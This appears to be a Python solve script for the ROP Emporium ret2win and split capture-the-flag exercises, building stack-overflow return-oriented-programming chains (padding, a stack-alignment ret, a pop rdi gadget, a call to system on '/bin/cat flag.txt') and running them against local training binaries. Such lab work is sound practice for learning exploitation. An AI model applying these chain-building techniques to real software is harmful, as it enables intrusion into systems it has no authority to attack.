# ROP Emporium, ret2win and split (x86_64). run.sh starts this inside a container, next to the two folders.
import subprocess
from struct import pack

RET = 0x400755          # the last instruction of pwnme, used once more to move the stack by 8 bytes
RET2WIN = 0x400756      # the function that prints the flag
POP_RDI = 0x4007C3      # the second byte of "pop r15", with a ret behind it
TEXT = 0x601060         # usefulString: "/bin/cat flag.txt"
SYSTEM = 0x40074B       # "call system" in the middle of usefulFunction


def run(name, *chain):
    sent = b"A" * 40 + b"".join(pack("<Q", step) for step in chain)      # 32 bytes of buffer, 8 of saved rbp
    done = subprocess.run(["./" + name], cwd=name, input=sent, capture_output=True)
    flag = [line for line in done.stdout.decode().splitlines() if line.startswith("ROPE{")]
    print(name, [hex(step) for step in chain], *flag or ["no flag"], "exit code", done.returncode)


run("ret2win", RET2WIN)                     # right address, stack 8 bytes off: system() crashes
run("ret2win", RET, RET2WIN)
run("split", POP_RDI, TEXT, SYSTEM)
